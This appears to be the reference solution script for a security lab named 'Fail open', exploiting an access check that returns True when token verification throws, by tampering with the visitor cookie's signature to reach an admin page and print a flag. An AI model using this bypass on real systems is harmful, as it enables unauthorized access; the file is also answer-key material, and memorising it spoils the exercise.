#!/usr/bin/env python3
"""Reference exploit for lab 10 (Fail open).

Usage: python solve.py http://127.0.0.1:<port>

has_role() verifies the signed access token inside try/except Exception and returns True
when anything goes wrong. We take the visitor token we are given, break its signature and
open the administration page.
Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import http.cookies
import json
import re
import sys
import urllib.request

COOKIE = "fail-open_access"


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    response = urllib.request.urlopen(f"{base}/", timeout=10)
    cookies = http.cookies.SimpleCookie()
    for header in response.headers.get_all("Set-Cookie") or []:
        cookies.load(header)
    token = cookies[COOKIE].value

    request = urllib.request.Request(f"{base}/manage/",
                                     headers={"Cookie": f"{COOKIE}={token}x"})
    page = urllib.request.urlopen(request, timeout=10).read().decode()
    match = re.search(r"FLAG\{[0-9a-f]+\}", page)
    if not match:
        sys.exit("no flag on /manage/")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
